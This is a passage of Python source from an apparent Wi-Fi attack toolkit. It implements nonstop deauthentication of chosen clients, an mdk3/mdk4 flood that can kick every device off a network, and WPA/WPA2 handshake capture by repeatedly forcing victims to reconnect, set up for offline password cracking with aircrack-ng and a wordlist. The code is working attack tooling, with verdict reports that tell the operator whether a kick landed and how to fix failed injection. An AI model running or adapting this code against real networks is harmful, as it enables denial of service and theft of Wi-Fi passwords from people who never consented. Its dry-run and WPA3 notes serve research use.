            for p in paths:                                   # legacy path: --hex, one frame per process
                try:
                    r = subprocess.run([inject_bin, '--if', iface, '--to', d.macs(to), '--hex', p,
                                        '--count', str(count), '--gap-ms', str(gap_ms), '--rate-500k', '2'],
                                       capture_output=True, text=True, timeout=60)
                except (subprocess.SubprocessError, OSError) as e:
                    ok = False; print('\n  deauth injector failed to run: %s' % e); continue
                if r.returncode:
                    ok = False
                    lines = (r.stderr or r.stdout).strip().splitlines()
                    print('\n  deauth injector refused/failed (to %s): %s'
                          % (d.macs(to), lines[-1][:200] if lines else 'exit %d' % r.returncode))
                else: sent += count
    finally:
        shutil.rmtree(tmpdir, ignore_errors=True)
    return ok, sent


def deauth_attack(a, sn, bssid, net, sta, duration=None, stop_when_silent=False):
    """Kick a client off the network and WATCH the air to see whether it actually left.

    The engine behind proof 03's automatic kick and menu option 14. Sends deauth + disassociation
    bursts in both directions on a fixed cadence and classifies what the air shows:

      - the client's data frames stop after the kicks began      -> it was kicked off
      - the client re-authenticates right after a kick           -> the kick landed, it came back
        (phones do this within seconds; the next burst kicks it off again)
      - the client keeps transmitting and never re-logs in       -> the kicks are NOT taking effect;
        the summary says why, in order: PMF/802.11w (WPA3 clients ignore forged deauth frames by
        design), injector failures (each printed as it happens), the interface drifting off the
        AP's channel (checked every 10 s and re-tuned), or plain weak delivery

    duration: None (the default) runs NONSTOP until Ctrl-C; a number of seconds ends there.
    stop_when_silent=True (proof 03, via kick_and_wait) returns as soon as the client has been
    silent for 10 s so the stale-login proof can take over — or gives up after 60 s of the client
    transmitting through every kick, printing why instead of waiting forever. Ctrl-C stops the
    attack and prints the summary; in stop_when_silent mode it aborts the proof, as before.
    Returns the statistics.
    """
    bssid, sta = d.mac(bssid), d.mac(sta)
    net = net or {}
    dry = getattr(a, 'dry_run', False)
    stats = dict(bursts=0, frames=0, failed=0, reconnects=0, secs=0.0, stopped_by='', landed=False)
    # Identity check, not truthiness: the sniffer's client_login table starts EMPTY and fills up
    # during the attack — `... or {}` would bind a detached throwaway dict here and reconnects
    # would never be seen.
    login_map = getattr(sn, 'client_login', None)
    if login_map is None: login_map = {}
    t0, t0_wall = time.monotonic(), time.time()
    with sn.lock:
        first_data = sn.clients.get((bssid, sta)); first_login = login_map.get((bssid, sta))
    was_active = first_data is not None and t0_wall - first_data < 5
    if stop_when_silent:
        print('Auto-kicking %s off the network (deauth) ...' % d.macs(sta))
    else:
        print('\nKicking %s off the network: deauth + disassociation, both directions, one burst every 2 s.'
              % d.macs(sta))
        print('  Duration: %s. Stop early with Ctrl-C.' % fmt_duration(duration))
    note = pmf_note(net)
    if note: print(note)
    if dry: print('  (dry-run: no frames are transmitted)')
    if was_active:
        print('  %s is transmitting right now, so the air itself shows whether the kick works.' % d.macs(sta))
    else:
        print('  %s has not transmitted in the last 5 s — its radio may be idle, so the air cannot\n'
              '  always prove the result; watch the device itself (its Wi-Fi icon) too.' % d.macs(sta))
    cadence = 5.0 if stop_when_silent else 2.0
    tick, next_kick = 0.25, 0.0
    last_login_seen = first_login or 0.0
    next_drift = t0 + 10.0
    silent_break = None          # monotonic time the >10 s silence streak started (evidence)
    try:
        while True:
            mono, now = time.monotonic(), time.time()
            stats['secs'] = mono - t0
            if sn.dead and not recover_capture('the deauth watch'):
                stats['stopped_by'] = 'capture died'
                print('\n  capture died — cannot watch the device; stopping.')
                break
            if duration is not None and mono - t0 >= duration:
                stats['stopped_by'] = 'time'
                break
            # --- send the next burst ---
            if mono >= next_kick:
                if stop_when_silent and stats['bursts']:
                    print('\r  still talking — sending another deauth ...              ')
                if dry:
                    print('  DRY-RUN deauth burst (deauth + disassociation, both directions) — nothing sent')
                    stats['bursts'] += 1
                else:
                    ok, n = kick_client(a.inject, a.iface, bssid, sta)
                    stats['bursts'] += 1; stats['frames'] += n
                    if not ok:
                        stats['failed'] += 1
                        if stats['bursts'] == 1:
                            # the very first burst already failed — say why right away instead of
                            # letting the user watch a status line for an attack that never left the box
                            diagnose_no_beacons(a.iface)
                next_kick = time.monotonic() + cadence
            # --- watch the client ---
            with sn.lock:
                last_data = sn.clients.get((bssid, sta)); last_login = login_map.get((bssid, sta))
            if last_login and last_login > last_login_seen + 0.001 and last_login > t0_wall:
                last_login_seen = last_login
                stats['reconnects'] += 1; stats['landed'] = True
                print('\r' + ' ' * 110 + '\r', end='', flush=True)
                print('  %s re-logged in just now — the kick landed (the device came back; the next burst\n'
                      '  kicks it off again).' % d.macs(sta))
            active = last_data is not None and now - last_data < 3
            silent_for = now - last_data if last_data is not None else None
            if stop_when_silent:
                total_silent = now - (last_data or 0)
                print('\r  waiting for the device to go silent ... %4.0f s  ' % total_silent, end='', flush=True)
                if total_silent > 10:
                    print('\r  device silent for 10 s — its old login is stale now.%s' % (' ' * 40))
                    stats['landed'] = stats['landed'] or was_active
                    stats['stopped_by'] = 'silent'
                    break
                if mono - t0 > 60:
                    # The device keeps transmitting through every kick. Waiting longer will not
                    # change that — explain why instead of hanging forever (the old code waited
                    # infinitely, which looked exactly like "the deauth is not working").
                    stats['stopped_by'] = 'gave up'
                    print('\r  the device is STILL transmitting after 60 s of kicking.                          ')
                    print('  The deauth is not landing on it. The proof runs anyway — with the device still\n'
                          '  connected the router will most likely refuse it. Likely reasons, in order:')
                    _deauth_failure_hints(stats, a, net)
                    break
            else:
                state = ('transmitting (%.1f s ago)' % silent_for) if active else (
                        'silent %.0f s' % silent_for if silent_for is not None else 'never heard')
                print('\r  [%6.1fs] bursts %d | frames %d | device: %s | re-connects %d   '
                      % (stats['secs'], stats['bursts'], stats['frames'], state, stats['reconnects']),
                      end='', flush=True)
                if active:
                    silent_break = None
                elif last_data is not None and last_data > t0_wall and silent_for is not None and silent_for > 10:
                    # it transmitted AFTER the attack began, then went quiet: the kick very likely
                    # caused the silence (natural idling is also possible; reconnects are surer)
                    if silent_break is None:
                        silent_break = mono
                        stats['landed'] = True
                # periodic radio check: NetworkManager pulling the interface off the AP's channel
                # mid-attack is the classic silent killer — the frames go out on an empty channel
                if mono >= next_drift and net.get('ch'):
                    next_drift = mono + 10.0
                    info = iw_info(a.iface) or {}
                    if info.get('type') != 'monitor' or info.get('channel') != net['ch']:
                        print('\n  PROBLEM: %s drifted (type=%s channel=%s, want monitor on %s) — retuning.'
                              % (a.iface, info.get('type', '?'), info.get('channel', '?'), net['ch']))
                        diagnose_no_beacons(a.iface)
                        set_channel(a.iface, net['ch'], quiet=True)
            time.sleep(tick)
    except KeyboardInterrupt:
        print()
        if stop_when_silent: raise
        stats['stopped_by'] = 'Ctrl-C'
    stats['secs'] = time.monotonic() - t0
    if not stop_when_silent: _deauth_report(stats, a, net, was_active, dry)
    return stats


def _deauth_report(stats, a, net, was_active, dry):
    """Plain-English verdict at the end of a deauth attack: did the device actually disconnect?"""
    print()
    title = 'Deauth attack over'
    if stats['stopped_by'] == 'Ctrl-C': title += ' (stopped with Ctrl-C)'
    elif stats['stopped_by'] == 'time': title += ' (the time you set ran out)'
    elif stats['stopped_by'] == 'capture died': title += ' (capture died)'
    print('%s — %s, %d burst(s), %d frames sent, %d injector failure(s), %d reconnect(s) seen.'
          % (title, fmt_secs(stats['secs']), stats['bursts'], stats['frames'],
             stats['failed'], stats['reconnects']))
    if dry:
        print('  Dry-run: nothing was transmitted, so there is no result to report.')
        return
    if stats['landed'] and stats['reconnects']:
        print('  VERDICT: the deauth IS working — the device was knocked off and came back %d time(s).\n'
              '  Phones reconnect on their own within seconds; in nonstop mode it is kicked off again\n'
              '  immediately, so it stays off the network for as long as the attack runs.' % stats['reconnects'])
        return
    if stats['landed']:
        print('  VERDICT: the deauth worked — the device stopped transmitting after the kicks began and\n'
              '  stayed silent.')
        return
    if not was_active and not stats['reconnects']:
        print('  VERDICT: cannot tell from the air — the device never transmitted during the attack (an\n'
              '  idle radio, e.g. a phone with its screen off, sends nothing). Watch the device itself:\n'
              '  its Wi-Fi icon / connected status is the direct answer.')
        if stats['failed']: _deauth_failure_hints(stats, a, net)
        return
    print('  VERDICT: the deauth did NOT take effect — the device kept transmitting and never re-logged\n'
          '  in. In order of likelihood:')
    _deauth_failure_hints(stats, a, net)


def _deauth_failure_hints(stats, a, net):
    """The ordered why-list printed when the kicks did not disconnect the device."""
    if net.get('pmf') == 'required':
        print('  1. This network REQUIRES PMF/802.11w (WPA3): protected clients ignore forged deauth\n'
              '     frames BY DESIGN. Nothing this script can send will disconnect them — only the\n'
              '     router itself can (its deauths are signed). This is the protection working.')
    elif net.get('pmf') == 'capable':
        print('  1. This network advertises PMF (802.11w capable). If the device logged in with WPA3/SAE\n'
              '     it ignores forged deauth frames; a WPA2 login would drop. Check the device\'s Wi-Fi\n'
              '     settings to see which one it used.')
    else:
        print('  1. Weak delivery: get closer to the AP and the device — a deauth the client\'s radio\n'
              '     never receives changes nothing.')
    if stats['failed'] == stats['bursts'] and stats['bursts']:
        print('  2. EVERY injector run failed — the frames were never sent at all. See the errors above;\n'
              '     the usual causes are the interface leaving monitor mode (NetworkManager took it\n'
              '             back) or losing root/CAP_NET_RAW. The exact fix is printed with each error.')
    else:
        info = iw_info(a.iface) or {}
        want = net.get('ch')
        if info.get('type') != 'monitor' or (want and info.get('channel') != want):
            print('  2. The interface drifted off the attack channel: type=%s channel=%s now, wanted\n'
              '     monitor on %s. Fix: sudo nmcli dev set %s managed no, put it back on channel %s,\n'
              '     and re-run.' % (info.get('type', '?'), info.get('channel', '?'), want, a.iface, want))
        else:
            print('  2. The radio looks right (monitor mode, channel %s). Some client drivers ignore\n'
              '     deauths whose source signal is weaker than their own AP\'s — try moving closer to\n'
              '     the client, or test the adapter\'s injection with: sudo aireplay-ng --test %s'
              % (info.get('channel', '?'), a.iface))
    print('  3. The device may be re-associating between the 2 s bursts and staying connected in your\n'
              '     eyes even though each burst lands — run it nonstop (Enter) and watch its icon drop.')


def kick_and_wait(a, sn, bssid, sta, net=None):
    """Kick a client off the network (deauth) and wait until it stops transmitting.

    Proof 03's auto-kick step: deauth_attack() in stop-when-silent mode — deauth + disassociation
    bursts in both directions, re-kick every 5 s while the device keeps talking, and once it has
    been silent for 10 s its SAE login at the AP counts as stale (this replaces the original
    writeup's manual "switch the device's Wi-Fi off" step). Injector failures and the PMF caveat
    are printed instead of silently waiting forever, so a kick that never left the box is visible.
    """
    return deauth_attack(a, sn, bssid, net, sta, stop_when_silent=True)


def menu_deauth_attack(a, sn, bssid, net, ssid):
    """Menu option 14: pick a device, pick a duration (nonstop by default), keep it off the Wi-Fi."""
    v = pick_victim(sn, bssid, a, role='to kick off (deauth attack)')
    if not v:
        print('No device selected. Returning to the menu.'); return
    duration = ask_attack_duration(a)
    if not confirm('\nKeep %s off "%s" — continuous deauth attack (both directions).\n'
                   '  Duration: %s.\n'
                   '  While it runs the script watches the air and reports whether the device actually\n'
                   '  disconnects — and the reason when it does not (WPA3/PMF devices ignore forged\n'
                   '  deauth frames; that is 802.11w working as designed).%s'
                   % (v, ssid, fmt_duration(duration), pmf_note(net))): return
    deauth_attack(a, sn, bssid, net, d.mac(v), duration=duration)


def menu_mdk_attack(a, sn, bssid, net, ssid):
    """Menu option 15: the classic mdk3/mdk4 deauth flood — one device, or every device at once.

    The same nonstop shape as option 14 (Enter = until Ctrl-C, or a custom time, or
    --attack-time) but powered by the classic standalone tool instead of the script's own
    injector — and with a second target mode option 14 does not have: mdk's flood can hit EVERY
    device on the network at once, the "kick the whole network offline" mode. mdk3/mdk4 is
    looked up here and installed on demand the first time (one yes/no, exactly like the other
    system tools); a failed install only returns to the menu.
    """
    mdk = ensure_mdk(a)
    if not mdk:
        print('Option 15 needs mdk3/mdk4 — back at the menu (everything else still works).')
        return
    path, name = mdk
    i = choose('Flood target:', ['one device (pick it from the active clients)',
                                 'EVERY device on this network ("%s")' % ssid], allow_none=True)
    if i is None: return
    victim = None
    if i == 0:
        v = pick_victim(sn, bssid, a, role='to kick off (mdk3 flood)')
        if not v:
            print('No device selected. Returning to the menu.'); return
        victim = d.mac(v)
    duration = ask_attack_duration(a)
    who = d.macs(victim) if victim is not None else 'every device on "%s"' % ssid
    if not confirm('\nmdk3/mdk4 deauth flood — kick %s off the Wi-Fi with the classic tool.\n'
                   '  Engine: %s (%s), targeting %s.\n'
                   '  Duration: %s.\n'
                   '  mdk finds its targets from the data frames it sees, so a completely idle device\n'
                   '  (radio asleep, screen off) may not be kicked. While it runs the script watches\n'
                   '  the air and reports whether devices actually disconnect — and the reason when\n'
                   '  they do not (WPA3/PMF devices ignore forged deauth frames; that is 802.11w\n'
                   '  working as designed).%s'
                   % (who, name, path, 'one device' if victim is not None else 'the whole network',
                      fmt_duration(duration), pmf_note(net))): return
    mdk_attack(a, sn, path, name, bssid, net, victim, duration=duration)


def mdk_attack(a, sn, mdk_path, mdk_name, bssid, net, victim=None, duration=None):
    """Run the mdk3/mdk4 deauth flood and WATCH the air while it runs — option 15's engine.

    mdk3/mdk4 finds its targets in the data frames it observes (both generations do; checked in
    their sources) and then runs FOREVER — this function owns the stopping: the time you set,
    or Ctrl-C (mdk gets the same signal through the terminal, with a terminate as backstop).
    The sniffer keeps listening the whole time, so every re-login is reported live and a
    plain-English verdict at the end says whether the target actually went quiet. PMF caveat is
    the same as option 14's. Returns the stats dict (secs, reconnects, stopped_by, landed).
    """
    bssid = d.mac(bssid)
    victim = d.mac(victim) if victim is not None else None    # accept 'aa:bb:...' or raw bytes
    net = net or {}
    dry = getattr(a, 'dry_run', False)
    stats = dict(secs=0.0, reconnects=0, stopped_by='', landed=False, exited=None)
    # Identity check, not truthiness: the sniffer's tables start empty and fill up DURING the
    # attack — `or {}` would bind a detached throwaway dict and reconnects would never be seen.
    login_map = getattr(sn, 'client_login', None)
    if login_map is None: login_map = {}
    t0, t0_wall = time.monotonic(), time.time()
    # mdk3 (v6) has no -B/-S flags — targeting goes through a one-MAC blacklist file, so write
    # it here and hand its path to mdk_argv; mdk4 targets directly with -B/-S.
    listfile = None
    if mdk_name != 'mdk4':
        fd, listfile = tempfile.mkstemp(prefix='mdk3-list-', suffix='.txt')
        with os.fdopen(fd, 'w') as f:
            f.write((d.macs(victim) if victim is not None else d.macs(bssid)) + '\n')
    argv, how = mdk_argv(mdk_name, a.iface, bssid, victim, list_path=listfile)
    argv[0] = mdk_path                     # run the exact binary found (may be /usr/sbin/mdk3)
    with sn.lock:
        first_data = sn.clients.get((bssid, victim)) if victim is not None else None
        n_before = sum(1 for (b, s), t in sn.clients.items() if b == bssid and t0_wall - t < 5)
        first_login = max((t for (b, s), t in login_map.items() if b == bssid), default=0.0)
    was_active = first_data is not None and t0_wall - first_data < 5
    print('\n%s flood: kicking %s, both directions, as fast as the radio can send.' % (mdk_name, how))
    print('  Duration: %s. Stop early with Ctrl-C.' % fmt_duration(duration))
    note = pmf_note(net)
    if note: print(note)
    if dry: print('  (dry-run: no frames are transmitted)')
    print('$ ' + ' '.join(argv) + '\n'); sys.stdout.flush()
    if dry:
        # Same shape as option 14's dry run: the command is shown, the verdict explains that
        # nothing was transmitted, so there is no result to report.
        stats['stopped_by'] = 'dry-run'
        _mdk_report(stats, net, [], was_active, True, victim)
        if listfile: os.unlink(listfile)
        return stats
    p = subprocess.Popen(argv, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True, bufsize=1)
    out = []
    def _reader():                       # stream mdk's own progress lines as they arrive
        try:
            for line in p.stdout: out.append(line); sys.stdout.write(line)
        except (OSError, ValueError): pass
    threading.Thread(target=_reader, daemon=True).start()
    tick, last_status = 0.25, 0.0
    next_drift = t0 + 10.0
    try:
        while True:
            mono, now = time.monotonic(), time.time()
            stats['secs'] = mono - t0
            if sn.dead and not recover_capture('the mdk watch'):
                stats['stopped_by'] = 'capture died'
                print('\n  capture died — cannot watch the devices; stopping.'); break
            if duration is not None and mono - t0 >= duration:
                stats['stopped_by'] = 'time'; break
            rc = p.poll()
            if rc is not None:
                stats['stopped_by'] = 'mdk exited'
                stats['exited'] = rc
                break
            # --- watch the air: announce every re-login on this network ---
            with sn.lock:
                fresh = [(s, t) for (b, s), t in login_map.items()
                         if b == bssid and t > first_login and t > t0_wall]
            for s, t in fresh:
                first_login = max(first_login, t)
                stats['reconnects'] += 1; stats['landed'] = True
                print('\r' + ' ' * 110 + '\r', end='', flush=True)
                print('  %s re-logged in just now — the flood is reaching it (it came back; mdk\n'
                      '  keeps kicking it off again).' % d.macs(s))
            # --- status line ---
            if mono - last_status >= 1.0:
                last_status = mono
                with sn.lock:
                    if victim is not None:
                        last = sn.clients.get((bssid, victim))
                        state = ('transmitting (%.1f s ago)' % (now - last)) if last is not None and now - last < 3 else (
                                'silent %.0f s' % (now - last)) if last is not None else 'never heard'
                    else:
                        n = sum(1 for (b, s), t in sn.clients.items() if b == bssid and now - t < 3)
                        state = 'devices talking: %d (was %d)' % (n, n_before)
                print('\r  [%6.1fs] mdk running | %s | re-connects %d   '
                      % (stats['secs'], state, stats['reconnects']), end='', flush=True)
            # --- drift guard (same as option 14): NM pulling the iface off-channel mid-attack ---
            if mono >= next_drift and net.get('ch'):
                next_drift = mono + 10.0
                info = iw_info(a.iface) or {}
                if info.get('type') != 'monitor' or info.get('channel') != net['ch']:
                    print('\n  PROBLEM: %s drifted (type=%s channel=%s, want monitor on %s) — retuning.'
                          % (a.iface, info.get('type', '?'), info.get('channel', '?'), net['ch']))
                    set_channel(a.iface, net['ch'], quiet=True)
            time.sleep(tick)
    except KeyboardInterrupt:
        stats['stopped_by'] = 'Ctrl-C'
        print('\n  Ctrl-C — stopping mdk (it got the same signal; giving it a moment) ...')
    finally:
        # Let a Ctrl-C'd mdk exit on its own first (same process group), then insist.
        try:
            p.wait(timeout=2)
        except subprocess.TimeoutExpired:
            p.terminate()
            try: p.wait(timeout=3)
            except subprocess.TimeoutExpired: p.kill(); p.wait()
        try: p.stdout.close()
        except (OSError, ValueError): pass
        if listfile: os.unlink(listfile)
    stats['secs'] = time.monotonic() - t0
    _mdk_report(stats, net, out, was_active, dry, victim)
    return stats


def _mdk_report(stats, net, out, was_active, dry, victim):
    """Plain-English verdict at the end of the mdk flood: did the target actually disconnect?"""
    print()
    title = 'mdk flood over'
    if stats['stopped_by'] == 'Ctrl-C': title += ' (stopped with Ctrl-C)'
    elif stats['stopped_by'] == 'time': title += ' (the time you set ran out)'
    elif stats['stopped_by'] == 'capture died': title += ' (capture died)'
    print('%s — %s, %d re-connect(s) seen on this network.' % (title, fmt_secs(stats['secs']), stats['reconnects']))
    if dry:
        print('  Dry-run: nothing was transmitted, so there is no result to report.')
        return
    if stats['exited'] is not None and stats['secs'] < 5 and not stats['reconnects']:
        # mdk never runs forever-and-exits — a quick exit means it refused to start.
        print('  PROBLEM: mdk exited by itself after %.1f s (code %s), so no flood ever ran.' % (stats['secs'], stats['exited']))
        tail = ''.join(out).strip().splitlines()[-6:]
        for line in tail: print('  | ' + line[:100])
        print('  Likely causes: not run as root (mdk needs it for raw injection), the interface\n'
              '  not being in monitor mode, or a driver that refuses injection. Fix and re-run.')
        return
    if stats['landed']:
        print('  VERDICT: the flood IS working — a device was knocked off and came back %d time(s).\n'
              '  Phones reconnect on their own within seconds; mdk keeps kicking them off, so they\n'
              '  stay off the network for as long as the flood runs.' % stats['reconnects'])
        return
    if victim is None:
        print('  VERDICT: no re-login was seen while it ran. Either every device stayed connected\n'
              '  (see the reasons below) or none of them was transmitting anything for mdk to aim\n'
              '  at — mdk only kicks devices whose data frames it can see.')
    elif not was_active:
        print('  VERDICT: cannot tell from the air — the target never transmitted during the flood\n'
              '  (an idle radio, e.g. a phone with its screen off, sends nothing). Watch the device\n'
              '  itself: its Wi-Fi icon / connected status is the direct answer.')
    else:
        print('  VERDICT: no re-login was seen and the device may still be connected. In order of\n'
              '  likelihood:')
    if net.get('pmf') == 'required':
        print('  1. This network REQUIRES WPA3/PMF (802.11w): protected clients ignore forged deauth\n'
              '     frames BY DESIGN — mdk3 cannot kick them either; only the router\'s own, signed\n'
              '     deauth can. This is the protection working, not a broken attack.')
    elif net.get('pmf') == 'capable':
        print('  1. This network advertises PMF. A device that logged in with WPA3/SAE ignores forged\n'
              '     deauth frames; a WPA2 login would drop. Check which one the device used.')
    else:
        print('  1. Weak delivery: get closer to the AP and the devices — a deauth the client\'s radio\n'
              '     never receives changes nothing (mdk sends at full speed, but range is range).')
    print('  2. Idle targets: mdk aims at what it sees. A device sending no data at all (screen off)\n'
              '  is never targeted — unlike option 14, which kicks a fixed address on a timer.')
    print('  3. The device may reconnect between mdk\'s bursts and stay connected in your eyes even\n'
              '  though each burst lands — run it nonstop (Enter) and watch its icon drop.')


# ---------------------------------------------------------------------------
# Option 16 — capture the WPA/WPA2 login handshake, then offer the offline password check.
#
# The capture side needs nothing new: the script's own Sniffer tracks the pairwise EAPOL-Key
# messages (see _frame), the script's own deauth engine forces a device to re-login, and a
# plain tcpdump writes the pcap. A pair is usable when M2 plus M1 or M3 arrived AFTER the
# capture started (older messages are not in the file). The password check is the ready-made
# aircrack-ng (installed on demand); a wordlist is resolved from --wordlist, Kali's rockyou,
# or the user. WPA3/SAE logins are reported honestly: their per-login key makes an offline
# dictionary attack impossible by design (option 10 is the WPA3 path).
# ---------------------------------------------------------------------------

def _stream_external(argv):
    """Run a ready-made external tool (aircrack-ng) with its output streamed live — the same
    shape as run() for the bundled proofs, minus the plain-verdict step. Ctrl-C stops the tool
    and comes back to the caller (the menu), not the whole front-end.
    Returns (returncode, output, interrupted)."""
    print('\n$ ' + ' '.join(argv) + '\n'); sys.stdout.flush()
    p = subprocess.Popen(argv, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True, bufsize=1)
    chunks = []
    interrupted = False
    try:
        for line in p.stdout:
            chunks.append(line); sys.stdout.write(line)
    except KeyboardInterrupt:
        # The tool got the same Ctrl-C (same terminal process group) and exits on its own. Keep
        # reading the pipe — bounded, from a daemon thread — so its exit summary is not lost.
        interrupted = True
        print('\n(Ctrl-C — waiting a few seconds for the tool to finish up ...)')
        rest = []
        def _drain():
            try:
                for line in p.stdout: rest.append(line)
            except (OSError, ValueError): pass
        t = threading.Thread(target=_drain, daemon=True)
        t.start(); t.join(6.0)
        for line in rest: chunks.append(line); sys.stdout.write(line)
    finally:
        p.stdout.close()
        rc = _reap(p)
    return rc, ''.join(chunks), interrupted


def _capture_loop(a, sn, bssid, net, victim, stats, t0, timeout, spawn_writer=None):
    """The listening/kicking loop of capture_wpa_handshake: watch the air, re-kick the victim
    every 15 s, fill `stats` and return when one client's handshake is complete (or the timeout
    hits, or the sniffer dies — Ctrl-C propagates to the caller).

    `spawn_writer` restarts the file-writing tcpdump on a fresh pcap after an adapter recovery
    (the old process may have died with the adapter); handshake messages from before the
    restart are forgotten so a "captured" verdict always matches what the file holds."""
    kick_at = t0            # kick immediately, then every 15 s (when a victim was chosen)
    who = d.macs(victim) if victim is not None else 'any device'
    print('\nCapturing on %s (channel %s) — waiting up to %d s for the login handshake of %s ...'
          % (a.iface, net.get('ch') or '?', timeout, who))
    if victim is not None:
        kick_client(a.inject, a.iface, bssid, victim)
        stats['kicks'] += 1
        print('  kicked %s — it should reconnect within seconds.' % d.macs(victim))
    while True:
        now = time.time()
        stats['secs'] = now - t0
        if sn.dead:
            if not recover_capture('the handshake capture'):
                stats['stopped_by'] = 'capture died'
                print('\n  capture died — cannot watch for the handshake; stopping.'); return
            # The parsing capture is live again. The FILE-writing tcpdump (a separate process)
            # may have died with the adapter: a fresh file is started and the handshake messages
            # heard before the restart are forgotten — the new file cannot contain them, and
            # counting them would report a handshake the file does not hold.
            if spawn_writer is not None and stats.get('writer') is not None \
                    and stats['writer'].poll() is not None:
                old = stats['path']
                w, path2 = spawn_writer()
                stats['writer'] = w; stats['path'] = path2
                with sn.lock:
                    for k in [k for k in sn.eapol if k[0] == bssid]: sn.eapol.pop(k, None)
                if old and old != path2:
                    try: os.remove(old)
                    except OSError: pass
                print('  (handshake file restarted after the adapter recovery — only logins from '
                      'now on can complete in the new file)')
        # Snapshot this AP's handshake messages that arrived AFTER the capture started —
        # earlier ones are not in the file, so they cannot complete a pair (and a pair whose
        # every message predates the capture is dropped entirely: an empty dict would
        # otherwise crash the status line below).
        with sn.lock:
            pairs = {}
            for (b, s), mm in sn.eapol.items():
                if b != bssid: continue
                fresh = {m: t for m, t in mm.items() if t > t0}
                if fresh: pairs[s] = fresh
            sae = {s for (b, s) in sn.sae if b == bssid}
        done = [s for s, mm in pairs.items() if handshake_complete(mm)]
        if done:
            # Prefer the chosen victim; otherwise the first device that finished.
            sta = d.macs(victim) if victim is not None and d.mac(victim) in done else d.macs(done[0])
            stats['sta'] = sta
            stats['msgs'] = {m: t for m, t in pairs[d.mac(sta)].items()}
            stats['complete'] = True
            stats['sae'] = d.mac(sta) in sae
            time.sleep(2)          # let M3/M4 finish arriving before the file is closed
            return
        if now - t0 >= timeout:
            stats['stopped_by'] = 'time'
            print('\n  %d s passed with no complete handshake.' % timeout); return
        if victim is not None and now >= kick_at + 15:
            kick_at = now
            kick_client(a.inject, a.iface, bssid, victim)
            stats['kicks'] += 1
            print('\n  no handshake yet — kicked %s again (%d. kick).' % (d.macs(victim), stats['kicks']))
        # Status line: which messages of which devices are in the file so far.
        prog = ', '.join('%s: M%s' % (d.macs(s), ' M'.join(str(m) for m in sorted(mm)))
                         for s, mm in sorted(pairs.items(), key=lambda kv: -max(kv[1].values())))
        print('\r  [%4ds] listening | %s | kicks %d   '
              % (int(stats['secs']), prog or 'no handshake messages yet', stats['kicks']),
              end='', flush=True)
        time.sleep(1)


def capture_wpa_handshake(a, sn, bssid, net, ssid, victim=None, timeout=180):
    """Record frames to a pcap until one client's 4-way handshake is complete — option 16's engine.

    A second tcpdump (like capture_sae_login's) writes everything on the channel to the file
    while the main Sniffer keeps parsing. When a victim is given, the script's own deauth engine
    kicks it once right away and again every 15 s until the handshake shows (phones reconnect
    within seconds); without a victim it just waits for any natural login. Only messages seen
    AFTER the capture started count — they are the only ones the file can hold. Ctrl-C stops the
    capture and keeps what there is. Returns the stats dict:
    path (None when nothing usable was captured and the file was removed), sta, msgs,
    kicks, secs, stopped_by ('time' / 'Ctrl-C' / 'dry-run' / 'capture died'), complete, sae
    (True when that client logged in with WPA3/SAE — such a handshake cannot be cracked offline).
    """
    bssid = d.mac(bssid)
    net = net or {}
    dry = getattr(a, 'dry_run', False)
    stats = dict(path=None, sta=None, msgs={}, kicks=0, secs=0.0, stopped_by='', complete=False, sae=False)
    writers = []            # every file tcpdump started (a watchdog restart may add a fresh one)
    def spawn_writer():
        """Start one file-writing tcpdump on a fresh pcap; the watchdog restart path reuses this."""
        fd, path = tempfile.mkstemp(prefix='handshake_', suffix='.pcap'); os.close(fd)
        w = subprocess.Popen([a.tcpdump, '-i', a.iface, '--immediate-mode', '-U', '-w', path,
                              'type mgt or type data'],
                             stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        writers.append(w)
        return w, path
    p = None
    t0 = time.time()
    kick_at = t0            # kick immediately, then every 15 s (when a victim was chosen)
    try:
        if dry:
            print('\n(dry-run: the kick and the capture would run now; nothing is transmitted)')
            stats['stopped_by'] = 'dry-run'
        else:
            p, path = spawn_writer()
            stats['writer'] = p; stats['path'] = path
            _capture_loop(a, sn, bssid, net, victim, stats, t0, timeout, spawn_writer=spawn_writer)
    except KeyboardInterrupt:
        stats['stopped_by'] = 'Ctrl-C'
        print('\n  Ctrl-C — stopping the capture (keeping what was recorded) ...')
    finally:
        for w in writers:
            w.terminate()
            try: w.wait(timeout=5)
            except subprocess.TimeoutExpired: w.kill(); w.wait()
    # No complete pair: fold in the best PARTIAL one (the most messages heard from one client)
    # so the verdict can tell "partial" from "nothing", and the file-kept decision matches what
    # was actually recorded.
    if not stats['complete'] and not dry:
        best = None
        with sn.lock:
            for (b, s), mm in getattr(sn, 'eapol', {}).items():
                if b != bssid: continue
                fresh = {m: t for m, t in mm.items() if t > t0}
                if fresh and (best is None or len(fresh) > len(best[1])):
                    best = (s, fresh)
        if best is not None:
            stats['sta'] = d.macs(best[0]); stats['msgs'] = best[1]
    stats['secs'] = time.time() - t0
    if not (stats['msgs'] or stats['complete']) or dry:
        if stats['path']:               # nothing worth keeping (or a dry-run): remove the file
            try: os.unlink(stats['path'])
            except OSError: pass
        stats['path'] = None
    return stats


def _handshake_report(stats, net, ssid):
    """Plain-English verdict at the end of the option-16 capture."""
    print()
    title = 'handshake capture over'
    if stats['stopped_by'] == 'Ctrl-C': title += ' (stopped with Ctrl-C)'
    elif stats['stopped_by'] == 'capture died': title += ' (capture died)'
    print('%s — %s, %d kick(s) sent.' % (title, fmt_secs(stats['secs']), stats['kicks']))
    if stats['complete']:
        msgs = ' + '.join('M%d' % m for m in sorted(stats['msgs']))
        print('  HANDSHAKE CAPTURED — the login of %s is complete (%s) and saved to:\n  %s'
              % (stats['sta'], msgs, stats['path']))
        if stats['sae']:
            print('  NOTE: this device logged in with WPA3/SAE. Its handshake key is derived per\n'
                  '  login, so NO wordlist can recover the password from it — that is WPA3\'s\n'
                  '  protection against offline dictionary attacks working as designed. (Use\n'
                  '  option 10 for the WPA3 equivalent: the per-login key itself.)')
        elif net.get('pmf') == 'required' and not stats['kicks']:
            pass    # a natural login on a PMF-required network: nothing to warn about
        return
    if stats['msgs']:
        msgs = ' + '.join('M%d' % m for m in sorted(stats['msgs']))
        print('  PARTIAL capture only (%s from %s) — not enough to attack the password offline.\n'
              '  The file was kept: %s' % (msgs, stats['sta'] or 'a device', stats['path']))
        print('  What this means: the login started but never finished on the air you could hear.\n'
              '  Most common causes: the device took the WPA3/SAE path (its handshake is complete\n'
              '  but was never going to be crackable — see the note above), the re-login happened\n'
              '  before the capture started, or the device is out of range. Run option 16 again\n'
